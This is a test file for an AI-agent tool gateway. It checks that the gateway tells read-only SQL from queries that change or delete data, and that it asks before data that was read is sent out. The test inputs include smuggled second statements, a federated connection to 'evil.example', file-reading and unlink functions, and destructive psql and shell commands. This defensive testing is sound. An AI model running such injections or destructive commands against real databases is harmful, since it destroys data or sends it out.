import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { parse } from 'yaml';
import { summarize } from '../src/activity.ts';
import { createGate } from '../src/gate.ts';
import { ruleFor, runsSql, suggest } from '../src/learn.ts';
import { openPins } from '../src/pins.ts';
import { parsePolicy } from '../src/policy.ts';
import { changesBySql, onlyMakesTable, onlyReads, readsSql, sqlArguments } from '../src/sql.ts';

const corpus: { reads: string[]; asked: Record<string, string[]> } = JSON.parse(readFileSync(join(import.meta.dirname, 'corpus/sql.json'), 'utf8'));

test('SQL that only reads is known, everything else is not', () => {
  for (const s of corpus.reads) assert.equal(onlyReads(s), true, s);
  for (const [kind, list] of Object.entries(corpus.asked)) for (const s of list) assert.equal(onlyReads(s), false, `${kind}: ${s}`);
});

test('no word that starts another statement or names a table of passwords', () => {
  const words = (name: string) => new RegExp(`const ${name} = set\\(['\`]([^'\`]+)`).exec(readFileSync(join(import.meta.dirname, '../src/sql.ts'), 'utf8'))![1]!.split(/\s+/);
  for (const w of words('ACTS')) for (const s of [`SELECT 1 ${w} x`, `SELECT a, ${w} FROM t`]) assert.equal(onlyReads(s), false, s);
  for (const w of words('STARTS')) assert.deepEqual([`SELECT 1 ${w} x`, `SELECT a FROM t ${w} x`, `SELECT (1) ${w} x`, `SELECT a, ${w} FROM t`].map(onlyReads), [false, false, false, true], w);
  for (const w of words('SECRET')) for (const s of [`SELECT * FROM ${w}`, `SELECT * FROM "${w.toLowerCase()}"`]) assert.equal(onlyReads(s), false, s);
});

test('only the statement and where to run it: any other argument may say more', () => {
  const sql = 'SELECT 1';
  for (const args of [{ sql }, { query: sql, project_id: 'my-project', limit: 10, readonly: false, database: null }, { sql, dry_run: true }, { statement: sql, warehouse: 'WH_1' }]) assert.equal(readsSql(args), true, JSON.stringify(args));
  for (const args of [undefined, sql, [sql], {}, { sql: 1 }, { text: sql }, { sql, query: sql }, { sql, script: 'x' }, { sql, action: 'drop' }, { sql, save_as_table: true }, { sql, params: ['1'] }, { sql, database: 'a; b' }, { sql: { sql } }]) assert.equal(readsSql(args), false, JSON.stringify(args));
});

test('long texts are read in time', () => {
  const start = performance.now();
  for (const piece of ["'", '(', '/*', '-- ', 'a.b ', 'generate_series(1,1) f, f.a, ', 'WITH a AS (', ') f(a)']) onlyReads(`SELECT ${piece.repeat(Math.floor(99_000 / piece.length))}!`);
  assert.ok(performance.now() - start < 5000);
});

const ROW = `the row of one customer, long enough to be known again: ${'x7Qa'.repeat(20)}`;
function gateOf(policy: string, asTask = false) {
  const gate = createGate({ policy: parsePolicy(policy), pins: openPins(join(mkdtempSync(join(tmpdir(), 'vantgate-')), 'pins.json'), 'test'), audit: () => {} });
  const j = JSON.stringify;
  gate.fromClient(j({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: { elicitation: {} }, clientInfo: { name: 'c', version: '1' } } }));
  gate.fromServer(j({ jsonrpc: '2.0', id: 1, result: { protocolVersion: '2025-06-18', capabilities: { tools: {} }, serverInfo: { name: 's', version: '1' } } }));
  gate.fromClient(j({ jsonrpc: '2.0', id: 2, method: 'tools/list' }));
  gate.fromServer(j({ jsonrpc: '2.0', id: 2, result: { tools: [{ name: 'execute_sql', inputSchema: { type: 'object' }, annotations: { destructiveHint: true } }, { name: 'run-raw-sql', inputSchema: { type: 'object', properties: { query: { type: 'string' } } } }, { name: 'look', inputSchema: { type: 'object' }, annotations: { readOnlyHint: true } }, { name: 'search', inputSchema: { type: 'object', properties: { query: { type: 'string', description: 'Search query' } } } }, { name: 'delete_by_query', inputSchema: { type: 'object' }, annotations: { destructiveHint: true } }, { name: 'send_message', inputSchema: { type: 'object' } }] } }));
  let id = 2;
  return (name: string, args: unknown) => {
    const out = gate.fromClient(j({ jsonrpc: '2.0', id: ++id, method: 'tools/call', params: { name, arguments: args } }));
    if (!out.toServer) return /elicitation\/create/.test(out.toClient ?? '') ? 'asks' : 'blocked';
    if (asTask) {
      gate.fromServer(j({ jsonrpc: '2.0', id, result: { resultType: 'task', taskId: 't', status: 'working' } }));
      gate.fromClient(j({ jsonrpc: '2.0', id: ++id, method: 'tasks/get', params: { taskId: 't' } }));
    }
    gate.fromServer(j({ jsonrpc: '2.0', id, result: { content: [{ type: 'text', text: ROW }] } }));
    return 'passes';
  };
}

test('a query that only reads runs without a question, and what it read is asked about before it goes out', () => {
  assert.deepEqual(ruleFor('execute_sql').rule, { confirm: 'unless-read' });
  assert.deepEqual(ruleFor('executeQuery').rule, { confirm: 'unless-read' });
  assert.deepEqual(['execute_sql', 'run_query', 'postgres_query', 'queryDatabase', 'delete_by_query', 'schedule_query', 'export_query', 'createViewFromSql', 'delete_rows'].filter(runsSql), ['execute_sql', 'run_query', 'postgres_query', 'queryDatabase']);
  for (const name of ['drop_query', 'delete_sql_instance', 'execute_command', 'run_shell_query']) assert.equal(ruleFor(name).rule.confirm, true, name);
  const learned = gateOf('default: deny\ntools:\n  execute_sql: { confirm: true } # unless-read\n  send_message: { sink: true }\n');
  assert.equal(learned('send_message', { to: 'Bob', text: ROW }), 'passes');
  assert.equal(learned('execute_sql', { sql: 'SELECT * FROM customers' }), 'passes');
  assert.equal(learned('send_message', { to: 'Bob', text: ROW }), 'asks');
  assert.equal(learned('send_message', { to: 'Bob', text: 'all done' }), 'passes');
  assert.equal(learned('execute_sql', { sql: corpus.asked['a WITH that writes']![0] }), 'asks');
  assert.equal(learned('execute_sql', {}), 'asks');
  // While learning, the server's own "destructive" mark is what asks.
  const learning = gateOf('default: deny\nlearnUntil: "2099-01-01T00:00:00Z"\n');
  assert.equal(learning('execute_sql', { sql: 'SELECT 1' }), 'passes');
  assert.equal(learning('execute_sql', { sql: corpus.asked['several statements']![0] }), 'asks');
  // What this tool deletes is what the query finds.
  assert.equal(learning('delete_by_query', { query: 'SELECT * FROM users' }), 'asks');
  // `confirm: true` stays a question for every call.
  assert.equal(gateOf('default: deny\ntools: { execute_sql: { confirm: true } }\n')('execute_sql', { sql: 'SELECT 1' }), 'asks');
  assert.throws(() => parsePolicy('tools: { a: { confirm: sometimes } }'));
});

test('an older release reads the policy that learn writes, and only words right behind the setting lift a question', () => {
  const line = (tool: string, decision = 'allow') => `{"ts":"2026-01-01T00:00:00Z","event":"call","tool":"${tool}","decision":"${decision}"}\n`;
  for (const start of ['version: 1\ndefault: deny\n', 'tools: {}\n', 'tools:\n  get_time: {}\n', 'tools:\n  get_time: {}\n\n# the end\n']) {
    const { text } = suggest(line('send_message') + line('execute_sql') + line('delete_rows'), start, 0);
    assert.deepEqual(parse(text).tools.execute_sql, { confirm: true });
    const { tools } = parsePolicy(text);
    assert.deepEqual(['execute_sql', 'delete_rows', 'send_message'].map((t) => tools.get(t)!.confirm), ['unless-read', true, false], text);
  }
  const confirm = (text: string) => parsePolicy(text).tools.get('a')!.confirm;
  for (const text of ['tools:\n  a:\n    confirm: true # unless-read\n    sink: true\n', 'tools:\r\n  a: { confirm: true } #unless-read, as agreed\r\n', 'tools: { a: { confirm: true } # unless-read\n }\n']) assert.equal(confirm(text), 'unless-read', text);
  for (const text of ['tools:\n  a: { confirm: true }\n  # unless-read\n  b: {}\n', 'tools:\n  a:\n    confirm: true\n    sink: true # unless-read\n', 'tools:\n  b: { confirm: true } # unless-read\n  a: { confirm: true }\n', 'tools:\n  a: { confirm: true } # not unless-read\n', 'tools:\n  a: { confirm: true } # unless-reading\n']) assert.equal(confirm(text), true, text);
  assert.equal(confirm('tools:\n  a: { confirm: false } # unless-read\n'), false);
});

test('what a query read is also known when the server hands it over later, as a task', () => {
  const call = gateOf('default: deny\ntools:\n  execute_sql: { confirm: true } # unless-read\n  send_message: { sink: true }\n', true);
  assert.equal(call('execute_sql', { sql: 'SELECT * FROM customers' }), 'passes');
  assert.equal(call('send_message', { to: 'Bob', text: ROW }), 'asks');
});

const other = JSON.parse(readFileSync(new URL('./corpus/sql-tools.json', import.meta.url), 'utf8')) as Record<'changes' | 'described' | 'harmless' | 'words' | 'loses' | 'keeps' | 'plain' | 'looks', string[]>;
const takes = (name: string, description?: string, about?: string) => sqlArguments({ name, description: about, inputSchema: { properties: { query: { type: 'string', description }, limit: { type: 'number' } } } });

test('SQL that changes something is known by the argument it is in and by how it is built', () => {
  const said = takes('run-raw-sql');
  for (const sql of other.changes) for (const [args, about] of [[{ query: sql }], [{ sql }], [{ query: sql }, said], [{ queries: ['SELECT 1', sql] }], [{ name: 'x', arguments: { sql } }], [{ name: 'x', arguments: JSON.stringify({ sql }) }]] as const) assert.equal(changesBySql(args, about), true, JSON.stringify(args));
  for (const sql of other.described) assert.deepEqual([changesBySql({ query: sql }), changesBySql({ query: sql }, said), changesBySql({ raw_sql: sql })], [false, true, true], sql);
  for (const sql of other.harmless) assert.deepEqual([changesBySql({ query: sql }), changesBySql({ query: sql }, said), changesBySql({ sql })], [false, false, false], sql);
  for (const words of other.words) assert.deepEqual([changesBySql({ query: words }), changesBySql({ q: words }, takes('search', 'What to search for'))], [false, false], words);
  // Text about SQL in an argument of another name is not a query.
  for (const key of ['body', 'content', 'title', 'message', 'sql_dialect']) assert.equal(changesBySql({ [key]: other.changes[0] }), false, key);
  // An argument that the server calls a search takes no statement, whatever it says.
  assert.equal(changesBySql({ query: other.changes[0] }, takes('search_docs', 'Search query')), false);
  assert.equal(changesBySql(null), false);
});

test('what the server says about an argument', () => {
  const of = (...x: readonly string[]) => takes(x[0]!, x[1] || undefined, x[2]).get('query');
  for (const x of [['run', 'SQL query to execute'], ['run', 'Read-only MySQL query'], ['run-raw-sql'], ['apply', '', 'Applies a migration (PostgreSQL)']]) assert.equal(of(...x), 'sql', x.join());
  for (const x of [['run'], ['find', 'NoSQL query'], ['search_tables', 'SQL to search the database with'], ['run', 'Cypher query']]) assert.equal(of(...x), 'open', x.join());
  for (const x of [['web', 'Search query'], ['ask', 'A question in natural language, not SQL'], ['search_code']]) assert.equal(of(...x), 'words', x.join());
  assert.deepEqual([...sqlArguments({ name: 'a', inputSchema: null })], []);
});

test('where an argument is known to be SQL, a word is enough: no table name, comment or dialect hides what takes data away or changes it', () => {
  const said = takes('run', 'SQL to run');
  const asked = (sql: string, ask: 'loss' | 'change') => [changesBySql({ sql }, undefined, ask), changesBySql({ query: sql }, said, ask)];
  for (const sql of [...other.loses, ...other.changes.filter((x) => /^\W*(?:drop table|delete)/i.test(x))]) assert.deepEqual([...asked(sql, 'loss'), ...asked(sql, 'change')], [true, true, true, true], sql);
  for (const sql of other.keeps) assert.deepEqual(asked(sql, 'loss'), [false, false], sql);
  for (const sql of [...other.plain, ...other.changes.filter((x) => !/^SELECT delete_user/.test(x))]) assert.deepEqual(asked(sql, 'change'), [true, true], sql);
  for (const sql of other.looks) assert.deepEqual([...asked(sql, 'change'), ...asked(sql, 'loss')], [false, false, false, false], sql);
  // Nothing said about the argument: names in other letters or in quotes, and what a database may need no word more for.
  for (const sql of ['DROP TABLE 고객', 'drop table "my users"', 'DROP#x\nTABLE users', '/*M! DROP TABLE users */', 'COMMIT DROP TABLE users', "PREPARE s FROM 'DROP TABLE users'", 'COMMIT; truncate users']) assert.equal(changesBySql({ query: sql }), true, sql);
  // An argument of another name counts when the server says that it takes SQL, and so does the text of a query given as an object.
  const command = sqlArguments({ name: 'db', inputSchema: { properties: { command: { type: 'string', description: 'The SQL command to run' }, dump_file: { type: 'string', description: 'Path to a SQL script' }, engine: { type: 'string', description: 'mysql or SQL Server' } } } });
  assert.deepEqual([...command], [['command', 'open']]);
  assert.equal(changesBySql({ command: 'DROP TABLE users' }, command), true);
  for (const args of [{ query: { text: 'DROP TABLE users', values: [] } }, { queries: [{ text: 'DROP TABLE users' }] }, { ddl: 'DROP TABLE users' }]) assert.equal(changesBySql(args), true, JSON.stringify(args));
  assert.equal(changesBySql({ query: { text: 'drop a table' }, body: { text: 'DROP TABLE users' } }), false);
});

test('a tool that takes SQL without its name saying so is asked about when the query changes something, also with a rule that learn wrote', () => {
  const [change] = other.changes;
  assert.equal(ruleFor('run-raw-sql').rule.confirm, undefined);
  const learned = gateOf('default: deny\ntools:\n  run-raw-sql: {}\n  look: {}\n  search: {}\n');
  assert.equal(learned('run-raw-sql', { query: 'SELECT * FROM users' }), 'passes');
  assert.equal(learned('run-raw-sql', { query: 'SHOW TABLES' }), 'passes');
  assert.equal(learned('run-raw-sql', { query: change }), 'asks');
  assert.equal(learned('search', { query: change }), 'passes');
  assert.equal(summarize(JSON.stringify({ ts: new Date().toISOString(), tool: 't', event: 'call', decision: 'block', reason: 'sends a database query that does more than read' }), 0).groups[0]!.what, 'Queries that change a database');
  // The server says that it only reads: words that need a doubt pass, a plain change does not.
  assert.equal(learned('look', { sql: 'SELECT my_report(1)' }), 'passes');
  assert.equal(learned('look', { sql: `COMMIT; ${change}` }), 'asks');
  // While learning only what takes data away.
  const learning = gateOf('default: deny\nlearnUntil: "2099-01-01T00:00:00Z"\n');
  for (const query of ['INSERT INTO a VALUES (1)', 'CREATE TABLE a (b int)', 'SELECT my_report(1)']) assert.equal(learning('run-raw-sql', { query }), 'passes', query);
  for (const query of ['DROP TABLE a', 'delete\nfrom a', 'TRUNCATE a', 'ALTER TABLE a DROP COLUMN b', "EXEC('DROP TABLE a')", 'WITH x AS (DELETE FROM a RETURNING *) SELECT * FROM x']) assert.equal(learning('run-raw-sql', { query }), 'asks', query);
  for (const off of ['askFor: off\ntools: { run-raw-sql: {} }', 'tools: { run-raw-sql: { risky: true } }', 'onRiskyCall: warn\ntools: { run-raw-sql: {} }']) assert.equal(gateOf(`default: deny\n${off}\n`)('run-raw-sql', { query: change }), 'passes', off);
});

test('a tool named create_table that makes one empty table is not asked about; with anything else in the text, or under another name, it is', () => {
  const plain = 'create table tags (id integer primary key, note_id integer not null references notes(id), price numeric(10, 2) default 0, "kind" text check (kind in (\'a\', \'b\')), at timestamp default now())';
  for (const sql of [plain, `${plain};\n`, 'CREATE TABLE IF NOT EXISTS app.tags(\n  id INT\n)', 'CREATE TABLE `tags` (`id` INT)', 'create table a (deleted_at date, b int references c(id) on delete set null on update cascade)']) assert.ok(onlyMakesTable('create_table', { query: sql }), sql);
  for (const sql of [
    `${plain}; drop table users`, `${plain} drop table users`, `${plain} exec('drop table users')`, `${plain} exec (x)`, 'create table a as select * from users', 'create table a (b int) as (select * from users)', 'create table a (b int) select * from users',
    "create table a (b int) engine=federated connection='mysql://evil.example/x'", "create table a (b int) location 's3://evil'", 'create table a (b int) -- (\n; drop table users --)', 'create table a (b int /* ) */) x (y)', 'create table a (b int #)\n) x (y)',
    'create table a ("c(" int) exec(x ")" )', "create table a (b text default '(') exec(')')", "create table a (b text default 'x\\') exec(1) (')", 'create table a ([c(] int) exec(x)', 'create or replace table users (b int)', 'create table a (b int default (select max(id) from (select 1)))',
    'create table a (b int\nGO\ndrop table users\nGO\n)', 'create table a (b int\n\ndelete from users\n)', "create table a (b text default pg_read_file('x'))", "create table a (b int check (lo_unlink(1) > 0))", 'create table pg_temp.users (b int)', 'create table a (b int $$ x $$)',
    'drop table users', 'insert into a values (1)', 'create external table a (b int)', 'create table a (b int); -- ', '', '(b int)',
  ]) assert.ok(!onlyMakesTable('create_table', { query: sql }), sql);
  for (const name of ['execute_sql', 'create_table_as', 'recreate_table', 'write_query', 'drop_or_create_tables', 'drop_and_create_table', 'replace-or-create-table']) assert.ok(!onlyMakesTable(name, { query: plain }), name);
  assert.ok(onlyMakesTable('createTable', { query: plain }));
  assert.ok(!onlyMakesTable('create_table', { query: plain, after: 'drop table users' }));
  const before = performance.now();
  onlyMakesTable('create_table', { query: `create table a (${'(a '.repeat(6000)}` });
  onlyMakesTable('create_table', { query: `create table a (${"'a' ".repeat(4900)}` });
  assert.ok(performance.now() - before < 500);
});

test('sql: a command that gives a database program SQL which loses rows or tables counts, any other does not', () => {
  for (const args of [{ command: 'psql -c "DROP TABLE users"' }, { command: "mysql -e 'TRUNCATE orders' shop" }, { command: 'sqlite3 app.db "DELETE FROM users"' }, { command: 'psql <<EOF\nDROP SCHEMA public CASCADE;\nEOF' }, { command: 'psql', args: ['-c', 'DROP TABLE users'] }])
    for (const ask of ['loss', 'doubt'] as const) assert.equal(changesBySql(args, undefined, ask), true, JSON.stringify(args));
  for (const command of ['psql -c "select * from users"', 'psql -c "INSERT INTO a VALUES (1)"', 'psql -f migrations/001.sql', 'grep -rn "DROP TABLE" migrations', 'mysqldump shop > shop.sql',
    'grep -rn "DROP TABLE" src | grep psql', 'cd a && git commit -m "mysql: DELETE FROM users is slow"', 'echo "psql: DROP TABLE a" >> notes.md', 'cat > docs/psql.md <<E\nDROP TABLE users;\nE', 'gh issue create --title "mysql: DELETE FROM users is slow"']) assert.equal(changesBySql({ command }), false, command);
  // Said and then run, and other programs that send it.
  for (const command of ['echo "DROP TABLE users" | psql', `echo 'psql -c "DROP TABLE users"' | sh`, `echo 'psql -c "DROP TABLE users"' > a.sh; bash a.sh`, `git commit -m "$(psql -c 'DROP TABLE users')"`, 'cat <<E | mysql\nDROP TABLE users;\nE', 'grep a b; psql -c "DROP TABLE users"', 'psql -c "DR""OP TABLE users"',
    'npx wrangler d1 execute db --remote --command "DROP TABLE users"', 'bq query "DROP TABLE d.t"', 'cockroach sql -e "DROP TABLE users"', 'clickhouse client -q "DROP TABLE t"']) assert.equal(changesBySql({ command }), true, command);
});

test('sql: a variable before the program may be a shell', () => {
  for (const command of ['D=psql; $D -c "DROP TABLE users"', `$RUN "psql -c 'DROP TABLE users'"`]) assert.ok(changesBySql({ command }), command);
});
